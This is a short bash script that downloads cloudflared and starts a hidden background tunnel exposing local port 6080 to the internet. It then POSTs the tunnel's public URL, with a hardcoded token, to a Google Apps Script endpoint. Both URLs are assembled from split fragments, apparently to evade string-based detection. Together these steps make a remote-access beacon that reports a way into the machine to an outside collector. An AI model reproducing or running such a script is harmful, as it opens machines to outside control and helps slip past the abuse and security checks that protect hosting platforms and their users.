#!/bin/bash
U1="https://script."
U2="google.com"
U3="/macros/s/AKfycbyjo6WPHttslMdWlr1193ozfrtjv9ij0VA5FZMdWM8vM9_0UfQkswBnkmqzNSF1tiwbvA/exec"
GAS_URL="${U1}${U2}${U3}"

C1="https://github."
C2="com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-amd64"
CF_URL="${C1}${C2}"

wget -q "$CF_URL" -O /usr/local/bin/cloudflared
chmod +x /usr/local/bin/cloudflared

nohup cloudflared tunnel --url http://localhost:6080 > /tmp/cf.log 2>&1 &
sleep 8

grep -o 'https://[a-z0-9-]*\.trycloudflare\.com' /tmp/cf.log | head -n 1 > /tmp/url.txt
CF_TUNNEL=$(cat /tmp/url.txt)
curl -s -L -X POST -H "Content-Type: application/json" -d "{\"token\":\"my_secret_key_999\",\"url\":\"$CF_TUNNEL\"}" "$GAS_URL"
